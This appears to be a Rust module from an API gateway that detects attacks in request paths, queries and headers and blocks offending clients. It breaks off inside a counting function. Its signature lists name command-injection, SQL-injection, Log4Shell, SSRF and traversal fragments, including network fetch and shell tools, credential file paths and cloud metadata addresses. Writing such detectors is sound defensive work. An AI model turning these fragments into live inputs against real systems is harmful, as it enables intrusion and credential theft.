// Copyright 2026 The Dwarpal Authors
// SPDX-License-Identifier: Apache-2.0

//! Attack detection: spots requests that look like attacks and clients
//! that behave like attackers, keeps them as incidents (one per client and
//! kind of attack) for the dashboard, and emails a summary through
//! `[alerts.email]`.
//!
//! Two kinds of checks run after each request, in the logging step, so
//! they never delay or change it:
//!
//! - signatures: the decoded path, query, `user-agent` and `referer` are
//!   matched against patterns of common attacks (SQL injection, XSS, path
//!   traversal, command injection, Log4Shell, SSRF), probes for secret
//!   files and the names of attack tools;
//! - behaviour: per client address, counts of auth failures, 404s and
//!   requests over a window, against thresholds.
//!
//! No gateway sees every attack: one that looks like normal traffic, or
//! that hides inside a request body, passes these checks. They catch the
//! common, noisy ones that show in a request's line and headers.

use crate::config::AttacksConfig;
use crate::iplist::Block;
use crate::policy::AttackPolicy;
use crate::runtime::Shared;
use aho_corasick::AhoCorasick;
use async_trait::async_trait;
use pingora::server::ShutdownWatch;
use pingora::services::background::BackgroundService;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::net::IpAddr;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::Duration;

/// Most bytes of a path, query or header that are inspected.
const MAX_INSPECT: usize = 4096;
/// Most incidents kept; the one quiet the longest makes room.
const MAX_INCIDENTS: usize = 10_000;
/// Most client addresses counted at once, per shard.
const MAX_CLIENTS_PER_SHARD: usize = 8192;
const SHARDS: usize = 16;
/// An incident quiet this long is forgotten, so a return is new again.
const FORGET_AFTER_MS: u64 = 24 * 3600 * 1000;
/// Most incidents one email lists.
const EMAIL_LIST: usize = 25;
/// Most incidents the dashboard gets.
const VIEW_LIST: usize = 200;

/// A kind of attack.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Attack {
    SqlInjection,
    CommandInjection,
    Log4shell,
    PathTraversal,
    Ssrf,
    Xss,
    SensitiveFiles,
    BruteForce,
    Flood,
    Scanning,
    ScannerTool,
}

pub const ALL: [Attack; 11] = [
    Attack::SqlInjection,
    Attack::CommandInjection,
    Attack::Log4shell,
    Attack::PathTraversal,
    Attack::Ssrf,
    Attack::Xss,
    Attack::SensitiveFiles,
    Attack::BruteForce,
    Attack::Flood,
    Attack::Scanning,
    Attack::ScannerTool,
];

impl Attack {
    pub fn as_str(&self) -> &'static str {
        match self {
            Attack::SqlInjection => "sql_injection",
            Attack::CommandInjection => "command_injection",
            Attack::Log4shell => "log4shell",
            Attack::PathTraversal => "path_traversal",
            Attack::Ssrf => "ssrf",
            Attack::Xss => "xss",
            Attack::SensitiveFiles => "sensitive_files",
            Attack::BruteForce => "brute_force",
            Attack::Flood => "flood",
            Attack::Scanning => "scanning",
            Attack::ScannerTool => "scanner_tool",
        }
    }

    pub fn name(&self) -> &'static str {
        match self {
            Attack::SqlInjection => "SQL injection",
            Attack::CommandInjection => "Command injection",
            Attack::Log4shell => "Log4Shell (Log4j JNDI)",
            Attack::PathTraversal => "Path traversal",
            Attack::Ssrf => "Server-side request forgery",
            Attack::Xss => "Cross-site scripting",
            Attack::SensitiveFiles => "Probe for secret files",
            Attack::BruteForce => "Brute force on auth",
            Attack::Flood => "Request flood",
            Attack::Scanning => "Scanning for endpoints",
            Attack::ScannerTool => "Attack tool",
        }
    }

    pub fn severity(&self) -> &'static str {
        match self {
            Attack::SqlInjection
            | Attack::CommandInjection
            | Attack::Log4shell
            | Attack::PathTraversal
            | Attack::Ssrf => "high",
            Attack::Xss | Attack::SensitiveFiles | Attack::BruteForce | Attack::Flood => "medium",
            Attack::Scanning | Attack::ScannerTool => "low",
        }
    }

    fn rank(&self) -> u8 {
        match self.severity() {
            "high" => 0,
            "medium" => 1,
            _ => 2,
        }
    }

    /// What it means and what to do, in a sentence or two.
    pub fn advice(&self) -> &'static str {
        match self {
            Attack::SqlInjection => {
                "Request input was shaped to change a database query. Make sure the \
                 upstream only uses parameterized queries, and block the address if it \
                 goes on."
            }
            Attack::CommandInjection => {
                "Request input carried shell commands, to run them on the server. Make \
                 sure the upstream never passes request input to a shell."
            }
            Attack::Log4shell => {
                "The Log4j JNDI exploit (CVE-2021-44228). Make sure no upstream runs a \
                 Log4j 2 older than 2.17."
            }
            Attack::PathTraversal => {
                "An attempt to read files outside the folder meant to be served, such as \
                 /etc/passwd. Make sure the upstream never builds file paths from input."
            }
            Attack::Ssrf => {
                "An attempt to make a service fetch an internal address, such as the \
                 cloud metadata service that hands out credentials. Make sure the \
                 upstream only fetches URLs on an allow list."
            }
            Attack::Xss => {
                "Script was put in request input, to run in another user's browser. Make \
                 sure the upstream escapes what it echoes back."
            }
            Attack::SensitiveFiles => {
                "A look for secret files or admin pages, such as .env, .git or \
                 wp-login.php. Make sure none of them is served."
            }
            Attack::BruteForce => {
                "One client failed authentication again and again: most likely guessing \
                 passwords or API keys. Block the address or tighten the route's rate \
                 limit."
            }
            Attack::Flood => {
                "One client sent far more requests than usual: a possible denial of \
                 service or abusive scraping. Add or lower a rate limit."
            }
            Attack::Scanning => {
                "One client asked for many paths that do not exist: most likely mapping \
                 the API to find weak spots."
            }
            Attack::ScannerTool => {
                "Requests came from a known attack or vulnerability scanning tool. If it \
                 is not your own scan, block the address."
            }
        }
    }

    /// Whether the request itself carried the attack, so what the upstream
    /// answered matters.
    fn in_request(&self) -> bool {
        matches!(
            self,
            Attack::SqlInjection
                | Attack::CommandInjection
                | Attack::Log4shell
                | Attack::PathTraversal
                | Attack::Ssrf
                | Attack::Xss
        )
    }
}

/// One finished request, as attack detection sees it.
#[derive(Debug, Clone, Copy)]
pub struct Seen<'a> {
    pub ts_ms: u64,
    pub ip: IpAddr,
    pub method: &'a str,
    pub path: &'a str,
    pub query: &'a str,
    pub user_agent: &'a str,
    pub referer: &'a str,
    pub route: Option<&'a str>,
    pub status: u16,
    pub outcome: &'a str,
    /// A browser said another site made it send this request
    /// (`sec-fetch-site: cross-site`), as a page's `<img>` or form does.
    /// Such a request is reported but never gets its client blocked, or
    /// any page could have its visitors blocked by linking to an attack.
    pub cross_site: bool,
    /// Where a block for this request applies: `Some(project)` when the
    /// route's project has its own policy, so its thresholds block only
    /// its own routes; `None` everywhere.
    pub block_in: Option<&'a str>,
}

/// Where a block from traffic on project `project` applies: that project
/// alone when it has a policy of its own, as its own thresholds and rules
/// must not lock a client out of other projects; every route otherwise.
pub fn block_scope(cfg: &crate::config::Config, project: Option<usize>) -> Option<&str> {
    let p = cfg.projects.get(project?)?;
    p.policy.is_some().then_some(p.name.as_str())
}

/// How many requests that match an attack pattern a client must send in
/// a window before it is blocked for them. One alone could be a mistake,
/// or a search for an odd string.
pub const SIGNATURE_HITS_TO_BLOCK: u64 = 3;

// ---- signatures --------------------------------------------------------------

/// Patterns, written as people read them, and which parts of a request
/// they are looked for in.
struct Rule {
    attack: Attack,
    path: bool,
    query: bool,
    headers: bool,
    patterns: &'static [&'static str],
}

const RULES: &[Rule] = &[
    Rule {
        attack: Attack::Log4shell,
        path: true,
        query: true,
        headers: true,
        patterns: &[
            "${jndi:",
            "${${",
            "${lower:",
            "${upper:",
            "${env:",
            "${sys:",
            "${::-",
            "jndi:ldap:",
            "jndi:rmi:",
            "jndi:dns:",
        ],
    },
    Rule {
        attack: Attack::SqlInjection,
        path: true,
        query: true,
        headers: false,
        patterns: &[
            "union select",
            "union all select",
            "union(select",
            "' or '1'='1",
            "\" or \"1\"=\"1",
            "' or 1=1",
            "\" or 1=1",
            " or 1=1--",
            "' or ''='",
            "' or 'a'='a",
            "' and '1'='1",
            "' and 1=1",
            "') or ('1'='1",
            "' or true--",
            "1=1--",
            "';--",
            "' --",
            "sleep(",
            "pg_sleep(",
            "benchmark(",
            "waitfor delay",
            "information_schema",
            "xp_cmdshell",
            "load_file(",
            "into outfile",
            "into dumpfile",
            "extractvalue(",
            "updatexml(",
            "@@version",
            "; drop table",
            "'; drop",
            "; shutdown",
            "select * from",
            "char(0x",
            "concat(0x",
            "sysobjects",
            "' having 1=1",
        ],
    },
    Rule {
        attack: Attack::CommandInjection,
        path: true,
        query: true,
        headers: false,
        patterns: &[
            "; cat /",
            "| cat /",
            "&& cat /",
            "; ls -",
            "| ls -",
            "; id;",
            "| id;",
            "; whoami",
            "| whoami",
            "&& whoami",
            "`whoami`",
            "`id`",
            "$(whoami)",
            "$(id)",
            "$(cat ",
            "$(curl ",
            "$(wget ",
            "; uname",
            "| uname",
            "/bin/sh",
            "/bin/bash",
            "cmd.exe",
            "powershell -",
            "powershell.exe",
            "; wget http",
            "| wget http",
            "; curl http",
            "| curl http",
            "nc -e ",
            "${ifs}",
            "; ping -c",
            "| ping -c",
            "; chmod +x",
        ],
    },
    Rule {
        attack: Attack::PathTraversal,
        path: true,
        query: true,
        headers: false,
        patterns: &[
            "../",
            "..\\",
            "/etc/passwd",
            "/etc/shadow",
            "/etc/hosts",
            "c:\\windows",
            "c:/windows",
            "/proc/self/",
            "win.ini",
            "boot.ini",
            "\0",
        ],
    },
    Rule {
        attack: Attack::Ssrf,
        path: false,
        query: true,
        headers: false,
        patterns: &[
            "169.254.169.254",
            "metadata.google.internal",
            "100.100.100.200",
            "[fd00:ec2::254]",
            "file:///",
            "gopher://",
            "dict://",
            "ldap://",
            "0x7f000001",
            "2130706433",
        ],
    },
    Rule {
        attack: Attack::Xss,
        path: true,
        query: true,
        headers: false,
        patterns: &[
            "<script",
            "</script",
            "javascript:",
            "vbscript:",
            "onerror=",
            "onload=",
            "onmouseover=",
            "onfocus=",
            "onclick=",
            "ontoggle=",
            "<svg",
            "<iframe",
            "<img src",
            "<body",
            "srcdoc=",
            "document.cookie",
            "document.domain",
            "alert(",
            "prompt(",
            "confirm(",
            "expression(",
            "<object",
            "<embed",
        ],
    },
];

/// Paths that are secrets wherever they are asked for.
const SECRET_PATHS: &[&str] = &[
    "/.env",
    "/.git/",
    "/.git",
    "/.svn/",
    "/.hg/",
    "/.aws/",
    "/.ssh/",
    "/.htaccess",
    "/.htpasswd",
    "/.ds_store",
    "/.npmrc",
    "/.dockercfg",
    "/.docker/",
    "/.bash_history",
    "/wp-config.php",
    "/web.config",
    "/id_rsa",
    "/id_dsa",
    "/server-status",
    "/actuator/env",
    "/actuator/heapdump",
    "/config.json.bak",
    "/database.yml",
    "/credentials.json",
    "/.vscode/sftp.json",
    "/phpinfo.php",
];

/// Endings of backup and dump files.
const SECRET_ENDINGS: &[&str] = &[
    ".bak", ".sql", ".sql.gz", ".swp", ".old", ".orig", ".pem", ".key",
];

/// Admin pages of software attacks often look for. Only counted when no
/// route serves them, so a real WordPress behind the gateway is fine.
const PROBE_PATHS: &[&str] = &[
    "/wp-admin",
    "/wp-login.php",
    "/wp-content/",
    "/wp-includes/",
    "/xmlrpc.php",
    "/phpmyadmin",
    "/pma/",
    "/myadmin/",
    "/admin.php",
    "/cgi-bin/",
    "/vendor/phpunit",
    "/boaform/",
    "/hnap1",
    "/manager/html",
    "/solr/admin",
    "/console/login",
    "/jenkins/",
    "/owa/",
    "/autodiscover/",
    "/.well-known/../",
    "/shell.php",
    "/eval-stdin.php",
    "/telescope/requests",
    "/_ignition/",
];

/// `user-agent` words of attack and scanning tools.
const TOOLS: &[&str] = &[
    "sqlmap",
    "nikto",
    "nmap",
    "masscan",
    "zgrab",
    "nuclei",
    "wpscan",
    "dirbuster",
    "gobuster",
    "dirsearch",
    "ffuf",
    "feroxbuster",
    "wfuzz",
    "acunetix",
    "nessus",
    "openvas",
    "netsparker",
    "havij",
    "w3af",
    "hydra",
    "jorgee",
    "zmeu",
    "whatweb",
    "arachni",
    "commix",
    "xsstrike",
    "burpcollaborator",
    "interactsh",
    "nmaplowercheck",
    "fuzz faster u fool",
    "censysinspect",
    "qualys",
    "appscan",
    "skipfish",
    "vega/",
];

/// Patterns put in the same form as what they are matched against.
/// One automaton per part of a request, each pattern tagged with its
/// attack and the form shown. Pattern order is priority order.
struct Matchers {
    path: Set,
    query: Set,
    headers: Set,
    secret_paths: AhoCorasick,
    probes: AhoCorasick,
    tools: AhoCorasick,
}

struct Set {
    ac: AhoCorasick,
    /// The rule each pattern is from, by its place in `RULES`, its
    /// attack and the pattern as shown.
    tags: Vec<(usize, Attack, &'static str)>,
}

impl Set {
    fn build(pick: impl Fn(&Rule) -> bool) -> Set {
        let mut pats = Vec::new();
        let mut tags = Vec::new();
        for (n, r) in RULES.iter().enumerate().filter(|(_, r)| pick(r)) {
            for p in r.patterns {
                pats.push(canonical(p.as_bytes()));
                tags.push((n, r.attack, *p));
            }
        }
        Set {
            ac: dfa(&pats),
            tags,
        }
    }

    /// The match of the earliest pattern, by pattern order.
    fn find(&self, hay: &[u8]) -> Option<(usize, Attack, &'static str)> {
        self.ac
            .find_overlapping_iter(hay)
            .map(|m| m.pattern().as_usize())
            .min()
            .map(|i| self.tags[i])
    }
}

/// A DFA: a few hundred patterns, matched on every request.
fn dfa<P: AsRef<[u8]>>(pats: &[P]) -> AhoCorasick {
    AhoCorasick::builder()
        .kind(Some(aho_corasick::AhoCorasickKind::DFA))
        .build(pats)
        .expect("attack patterns build")
}

fn matchers() -> &'static Matchers {
    static M: OnceLock<Matchers> = OnceLock::new();
    M.get_or_init(|| Matchers {
        path: Set::build(|r| r.path),
        query: Set::build(|r| r.query),
        headers: Set::build(|r| r.headers),
        secret_paths: dfa(SECRET_PATHS),
        probes: dfa(PROBE_PATHS),
        tools: dfa(TOOLS),
    })
}

fn hex(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

/// Decodes `%XX` (and `%uXXXX` for ASCII), and `+` as a space in a query.
fn percent_decode(s: &[u8], plus: bool) -> Vec<u8> {
    let mut out = Vec::with_capacity(s.len());
    let mut i = 0;
    while i < s.len() {
        match s[i] {
            b'%' if i + 2 < s.len() => {
                if let (Some(h), Some(l)) = (hex(s[i + 1]), hex(s[i + 2])) {
                    out.push(h << 4 | l);
                    i += 3;
                    continue;
                }
                if (s[i + 1] == b'u' || s[i + 1] == b'U') && i + 5 < s.len() {
                    let d: Option<Vec<u8>> = s[i + 2..i + 6].iter().map(|&b| hex(b)).collect();
                    if let Some(d) = d
                        && d[0] == 0
                        && d[1] == 0
                    {
                        out.push(d[2] << 4 | d[3]);
                        i += 6;
                        continue;
                    }
                }
                out.push(b'%');
                i += 1;
            }
            b'+' if plus => {
                out.push(b' ');
                i += 1;
            }
            b => {
                out.push(b);
                i += 1;
            }
        }
    }
    out
}

/// Bytes no space is kept beside, as a table.
const PUNCT: [bool; 256] = {
    let mut t = [false; 256];
    let list = b";|&=()'\"<>,`{}:#-/";
    let mut i = 0;
    while i < list.len() {
        t[list[i] as usize] = true;
        i += 1;
    }
    t
};

/// Lower case, HTML entities for `< > " '` decoded, SQL comments and runs
/// of white space made one space, and no space beside punctuation, so
/// `UNION/**/SELECT` reads `union select` and `' OR '1' = '1` reads
/// `'or'1'='1`. Patterns go through the same steps.
fn canonical(src: &[u8]) -> Vec<u8> {
    let owned;
    let b: &[u8] = if src.contains(&b'&') {
        owned = entities(src.to_ascii_lowercase());
        &owned
    } else {
        src
    };
    let punct = |c: u8| PUNCT[c as usize];
    let space = |c: u8| matches!(c, b' ' | b'\t' | b'\n' | b'\r' | 0x0b | 0x0c);
    let mut out: Vec<u8> = Vec::with_capacity(b.len());
    let mut i = 0;
    let mut pending_space = false;
    while i < b.len() {
        let c = b[i].to_ascii_lowercase();
        if c == b'/' && b.get(i + 1) == Some(&b'*') {
            // A comment: skip to its end, keep it as a space.
            match b[i + 2..].windows(2).position(|w| w == b"*/") {
                Some(p) => i += p + 4,
                None => i = b.len(),
            }
            pending_space = true;
            continue;
        }
        if space(c) {
            pending_space = true;
            i += 1;
            continue;
        }
        if pending_space {
            let prev = out.last().copied();
            if prev.is_some_and(|p| !punct(p)) && !punct(c) {
                out.push(b' ');
            }
            pending_space = false;
        }
        out.push(c);
        i += 1;
    }
    // A trailing space can end a pattern such as `nc -e `.
    if pending_space && out.last().is_some_and(|p| !punct(*p)) {
        out.push(b' ');
    }
    out
}

/// HTML entities for `< > " '` decoded, in lower case text.
fn entities(mut b: Vec<u8>) -> Vec<u8> {
    for (from, to) in [
        (&b"&lt;"[..], b'<'),
        (b"&gt;", b'>'),
        (b"&quot;", b'"'),
        (b"&#39;", b'\''),
        (b"&#x27;", b'\''),
        (b"&#60;", b'<'),
        (b"&#x3c;", b'<'),
    ] {
        if b.windows(from.len()).any(|w| w == from) {
            let mut out = Vec::with_capacity(b.len());
            let mut i = 0;
            while i < b.len() {
                if b[i..].starts_with(from) {
                    out.push(to);
                    i += from.len();
                } else {
                    out.push(b[i]);
                    i += 1;
                }
            }
            b = out;
        }
    }
    b
}

fn clip(s: &str) -> &[u8] {
    let b = s.as_bytes();
    &b[..b.len().min(MAX_INSPECT)]
}

/// Decoded twice, for input encoded twice to slip past a single decode.
fn decoded(s: &str, plus: bool) -> std::borrow::Cow<'_, [u8]> {
    let mut b = std::borrow::Cow::Borrowed(clip(s));
    for _ in 0..2 {
        if !b.contains(&b'%') && !(plus && b.contains(&b'+')) {
            break;
        }
        b = std::borrow::Cow::Owned(percent_decode(&b, plus));
    }
    b
}

/// The attack a request carries, and the pattern that gave it away.
pub fn inspect(r: &Seen) -> Option<(Attack, &'static str)> {
    let m = matchers();
    let path = decoded(r.path, false);
    let query = decoded(r.query, true);
    let lower_path = path.to_ascii_lowercase();

    // The best match over the parts: the earliest rule wins.
    let mut best: Option<(usize, Attack, &'static str)> = None;
    let mut consider = |set: &Set, hay: &[u8]| {
        if let Some(hit) = set.find(hay)
            && best.is_none_or(|b| hit.0 < b.0)
        {
            best = Some(hit);
        }
    };
    consider(&m.path, &canonical(&path));
    if !query.is_empty() {
        consider(&m.query, &canonical(&query));
    }
    let mut ua = Vec::new();
    for (n, h) in [r.user_agent, r.referer].into_iter().enumerate() {
        if !h.is_empty() {
            let c = canonical(&decoded(h, false));
            consider(&m.headers, &c);
            if n == 0 {
                ua = c;
            }
        }
    }
    if let Some((_, attack, shown)) = best {
        return Some((attack, shown));
    }

    let segment_end = |at: usize| matches!(lower_path.get(at), None | Some(b'/' | b'.' | b'?'));
    for hit in m.secret_paths.find_overlapping_iter(&lower_path) {
        let s = SECRET_PATHS[hit.pattern().as_usize()];
        if s.ends_with('/') || segment_end(hit.end()) {
            return Some((Attack::SensitiveFiles, s));
        }
    }
    for e in SECRET_ENDINGS {
        if lower_path.ends_with(e.as_bytes()) {
            return Some((Attack::SensitiveFiles, e));
        }
    }
    if r.outcome == "no_route"
        && let Some(hit) = m.probes.find(&lower_path)
    {
        return Some((
            Attack::SensitiveFiles,
            PROBE_PATHS[hit.pattern().as_usize()],
        ));
    }
    if let Some(hit) = m.tools.find(&ua) {
        return Some((Attack::ScannerTool, TOOLS[hit.pattern().as_usize()]));
    }
    // A route's bot rules refused its user agent: a signal like a tool's
    // name, so a client that keeps coming back can be blocked. A missing
    // agent (`deny_empty`) is more often a careless client than an attack.
    if r.outcome == crate::bots::ERROR && !r.user_agent.trim().is_empty() {
        return Some((Attack::ScannerTool, BOT_RULES));
    }
    None
}

/// The pattern shown for a request a route's `[route.bots]` refused.
pub const BOT_RULES: &str = "a route's bot rules";

// ---- behaviour -------------------------------------------------------------

#[derive(Default)]
struct Counts {
    window_start_ms: u64,
    requests: u64,
    auth_failed: u64,
    not_found: u64,
    /// Requests that matched an attack pattern.
    signatures: u64,
    /// Which of brute force, scanning and flood this window already
    /// reported.
    reported: [bool; 3],
}

/// A threshold a client went past, with how many requests it counts.
struct Breach {
    attack: Attack,
    hits: u64,
    detail: String,
}

fn shard_of(ip: &IpAddr) -> usize {
    use std::hash::BuildHasher;
    static SEED: OnceLock<std::collections::hash_map::RandomState> = OnceLock::new();
    (SEED.get_or_init(Default::default).hash_one(ip) as usize) % SHARDS
}

/// Clients are counted by address, an IPv6 client by its /64, which one
/// machine usually holds whole.
fn client_key(ip: IpAddr) -> IpAddr {
    match ip.to_canonical() {
        IpAddr::V6(a) => IpAddr::V6((u128::from(a) & !((1u128 << 64) - 1)).into()),
        v4 => v4,
    }
}

/// A client (an IPv6 client by its /64) in a project, or in none.
type ClientScope = (IpAddr, Option<usize>);

// ---- incidents -------------------------------------------------------------

/// One request that shows what the attack looked like.
#[derive(Debug, Clone, Serialize, PartialEq)]
pub struct Example {
    pub method: String,
    /// The path and query, cut short and with control characters shown
    /// as `\xNN`.
    pub target: String,
    pub user_agent: String,
    pub status: u16,
    /// The pattern that matched, or the count that went past a threshold.
    pub matched: String,
}

/// Attacks of one kind from one client.
#[derive(Debug, Clone, Serialize)]
pub struct Incident {
    pub client_ip: IpAddr,
    pub attack: Attack,
    #[serde(serialize_with = "ser_ts")]
    pub first_seen: u64,
    #[serde(serialize_with = "ser_ts")]
    pub last_seen: u64,
    /// Requests that were part of it.
    pub hits: u64,
    /// Routes it reached, at most 5. `-` for no route.
    pub routes: Vec<String>,
    pub example: Example,
    /// Whether the upstream answered a request carrying it with a 2xx.
    pub passed: bool,
    /// Until when the client was blocked for it, if it was.
    #[serde(serialize_with = "ser_opt_ts")]
    pub blocked_until: Option<u64>,
    #[serde(skip)]
    reported_hits: u64,
    #[serde(skip)]
    last_email_ms: u64,
}

fn ser_ts<S: serde::Serializer>(ms: &u64, s: S) -> Result<S::Ok, S::Error> {
    s.serialize_str(&crate::access_log::format_unix_millis(*ms as i64))
}

/// Text from a request, safe for an email or a table: at most `max`
/// characters, control characters written as `\xNN`.
fn shown(s: &str, max: usize) -> String {
    let mut out = String::new();
    for (n, c) in s.chars().enumerate() {
        if n == max {
            out.push('…');
            break;
        }
        if c.is_control() {
            out.push_str(&format!("\\x{:02x}", c as u32 & 0xff));
        } else {
            out.push(c);
        }
    }
    out
}

/// What an email reports about one incident.
#[derive(Debug, Clone)]
pub struct Report {
    pub incident: Incident,
    /// Requests since it was last reported.
    pub new_hits: u64,
    /// False for an attack reported before that goes on.
    pub first: bool,
}

/// Where the last attack email stands.
#[derive(Debug, Clone, Default, Serialize)]
struct LastEmail {
    #[serde(serialize_with = "ser_opt_ts")]
    at: Option<u64>,
    incidents: usize,
    delivery: String,
}

fn ser_opt_ts<S: serde::Serializer>(ms: &Option<u64>, s: S) -> Result<S::Ok, S::Error> {
    match ms {
        Some(ms) => ser_ts(ms, s),
        None => s.serialize_none(),
    }
}

/// Attacks seen, for email and the dashboard.
pub struct Detector {
    /// Per client and project counts, sharded by client.
    clients: Vec<Mutex<HashMap<ClientScope, Counts>>>,
    incidents: Mutex<HashMap<(IpAddr, Attack), Incident>>,
    totals: [AtomicU64; ALL.len()],
    last_email: Mutex<LastEmail>,
    /// Blocks by client; one client can have a block everywhere and
    /// blocks in some projects.
    blocked: Mutex<HashMap<IpAddr, Vec<Blocked>>>,
    /// What `blocked` holds, published for the request path.
    live: arc_swap::ArcSwap<HashMap<IpAddr, Vec<Live>>>,
    /// How many addresses are blocked, so the request path skips the lock
    /// when none is.
    blocked_count: std::sync::atomic::AtomicUsize,
}

/// A client address the gateway refuses for a while.
#[derive(Debug, Clone, Serialize)]
pub struct Blocked {
    /// The address, or for IPv6 its /64.
    pub client_ip: IpAddr,
    #[serde(serialize_with = "ser_ts")]
    pub since: u64,
    #[serde(serialize_with = "ser_ts")]
    pub until: u64,
    /// The attack that blocked it, or none for a block from the dashboard.
    pub attack: Option<Attack>,
    /// The project whose routes it is refused on; none for every route.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub project: Option<String>,
    pub reason: String,
    /// Requests refused since.
    pub refused: u64,
    /// Counts refusals without a lock; `refused` is read from it.
    #[serde(skip)]
    refusals: Arc<AtomicU64>,
}

/// A block as the request path reads it, from a snapshot that needs no
/// lock, so a long block list during an attack never makes every request
/// wait on one mutex.
#[derive(Debug)]
struct Live {
    project: Option<String>,
    until: u64,
    refusals: Arc<AtomicU64>,
}

impl Default for Detector {
    fn default() -> Self {
        // Build the pattern automata now, not on the first request after
        // start, which would wait for them.
        matchers();
        Detector {
            clients: (0..SHARDS).map(|_| Mutex::new(HashMap::new())).collect(),
            incidents: Mutex::new(HashMap::new()),
            totals: Default::default(),
            last_email: Mutex::new(LastEmail::default()),
            blocked: Mutex::new(HashMap::new()),
            live: Default::default(),
            blocked_count: Default::default(),
        }
    }
}

fn lock<T>(m: &Mutex<T>) -> std::sync::MutexGuard<'_, T> {
    m.lock().unwrap_or_else(|e| e.into_inner())
}

impl Detector {
    /// Checks one finished request. Cheap when it is plain.
    /// `trusted` are the proxies in front of the gateway: never blocked,
    /// like loopback and `ignore`.
    /// `cfg` is the policy of the request's route (or the global one), and
    /// `project` its project: clients are counted per project, against
    /// that project's thresholds.
    pub fn observe(
        &self,
        cfg: &AttackPolicy,
        project: Option<usize>,
        ignore: &[Block],
        trusted: &[Block],
        r: &Seen,
    ) {
        // A refused request is the block working, not news.
        if r.outcome == "blocked" || ignore.iter().any(|b| b.contains(r.ip)) {
            return;
        }
        let mut found = Vec::new();
        if cfg.signatures
            && let Some((attack, pattern)) = inspect(r)
        {
            // Blocked only once the client has sent a few in a window.
            let enough = !r.cross_site
                && cfg.block.matches(attack)
                && self.signature_hits(cfg, project, r) >= SIGNATURE_HITS_TO_BLOCK;
            found.push((attack, 1, format!("matched {pattern}"), enough));
        }
        // A request another site made a browser send says nothing about
        // its client's own behaviour, so it isn't counted.
        if !r.cross_site {
            for b in self.count(cfg, project, r) {
                found.push((b.attack, b.hits, b.detail, true));
            }
        }
        for (attack, hits, detail, enough) in found {
            let block =
                enough && !r.cross_site && cfg.block.matches(attack) && may_block(r.ip, trusted);
            let until = block.then(|| {
                self.block(
                    r.ip,
                    r.ts_ms,
                    cfg.block_minutes,
                    Some(attack),
                    attack.name().to_string(),
                    r.block_in.map(str::to_string),
                )
            });
            self.record(r, attack, hits, detail, until);
        }
    }

    /// Blocks `ip` (its /64 for IPv6) for `minutes` from `now_ms`, or
    /// longer if it already is, on `project`'s routes or (`None`) on every
    /// route. Returns until when.
    pub fn block(
        &self,
        ip: IpAddr,
        now_ms: u64,
        minutes: u64,
        attack: Option<Attack>,
        reason: String,
        project: Option<String>,
    ) -> u64 {
        let key = client_key(ip);
        let until = now_ms + minutes * 60_000;
        let mut b = lock(&self.blocked);
        let list = b.entry(key).or_default();
        list.retain(|x| x.until > now_ms);
        if let Some(cur) = list.iter_mut().find(|x| x.project == project) {
            if until > cur.until {
                cur.until = until;
            }
            let until = cur.until;
            self.recount(&b);
            return until;
        }
        list.push(Blocked {
            client_ip: key,
            since: now_ms,
            until,
            attack,
            reason,
            project,
            refused: 0,
            refusals: Default::default(),
        });
        log_block(list.last().expect("just pushed"));
        self.recount(&b);
        until
    }

    /// Publishes the block list to the request path, after a change.
    fn recount(&self, b: &HashMap<IpAddr, Vec<Blocked>>) {
        let live = b
            .iter()
            .map(|(ip, list)| {
                let v = list
                    .iter()
                    .map(|x| Live {
                        project: x.project.clone(),
                        until: x.until,
                        refusals: Arc::clone(&x.refusals),
                    })
                    .collect();
                (*ip, v)
            })
            .collect();
        self.live.store(Arc::new(live));
        self.blocked_count
            .store(b.values().map(Vec::len).sum(), Ordering::Relaxed);
    }

    /// Lifts every block of an address. False when it was not blocked.
    pub fn unblock(&self, ip: IpAddr) -> bool {
        let mut b = lock(&self.blocked);
        let gone = b.remove(&client_key(ip)).is_some();
        self.recount(&b);
        gone
    }

    /// For a client blocked on a route of `project` (`""` for none), the
    /// seconds left on its block, counting the request as refused. Costs
    /// one atomic load when nothing is blocked.
    pub fn blocked_for(&self, ip: IpAddr, project: &str, now_ms: u64) -> Option<u64> {
        if self.blocked_count.load(Ordering::Relaxed) == 0 {
            return None;
        }
        let live = self.live.load();
        let entry = live
            .get(&client_key(ip))?
            .iter()
            .filter(|x| x.until > now_ms)
            .filter(|x| x.project.as_deref().is_none_or(|p| p == project))
            .max_by_key(|x| x.until)?;
        entry.refusals.fetch_add(1, Ordering::Relaxed);
        Some((entry.until - now_ms).div_ceil(1000))
    }

    /// How many blocks there are now.
    pub fn blocked_now(&self) -> usize {
        self.blocked_count.load(Ordering::Relaxed)
    }

    /// The blocks, the latest first.
    pub fn blocked_list(&self, now_ms: u64) -> Vec<Blocked> {
        let mut v: Vec<Blocked> = lock(&self.blocked)
            .values()
            .flatten()
            .filter(|b| b.until > now_ms)
            .cloned()
            .map(|mut b| {
                b.refused = b.refusals.load(Ordering::Relaxed);
                b
            })
            .collect();
        v.sort_by_key(|b| std::cmp::Reverse(b.since));
        v
    }

    /// Counts one more request matching an attack pattern from this client
    /// in this project's window; how many there have been.
    fn signature_hits(&self, cfg: &AttackPolicy, project: Option<usize>, r: &Seen) -> u64 {
        let client = client_key(r.ip);
        let key = (client, project);
        let window_ms = cfg.window_secs.max(1) * 1000;
        let mut shard = lock(&self.clients[shard_of(&client)]);
        if shard.len() >= MAX_CLIENTS_PER_SHARD && !shard.contains_key(&key) {
            shard.retain(|_, c| r.ts_ms.saturating_sub(c.window_start_ms) < window_ms);
            if shard.len() >= MAX_CLIENTS_PER_SHARD {
                return 0;
            }
        }
        let c = shard.entry(key).or_default();
        if r.ts_ms.saturating_sub(c.window_start_ms) >= window_ms {
            *c = Counts {
                window_start_ms: r.ts_ms,
                ..Counts::default()
            };
        }
        c.signatures += 1;
        c.signatures
    }

    fn count(&self, cfg: &AttackPolicy, project: Option<usize>, r: &Seen) -> Vec<Breach> {
        if cfg.brute_force == 0 && cfg.scan == 0 && cfg.flood == 0 {
            return Vec::new();
        }
        let client = client_key(r.ip);
        let key = (client, project);
        let window_ms = cfg.window_secs * 1000;
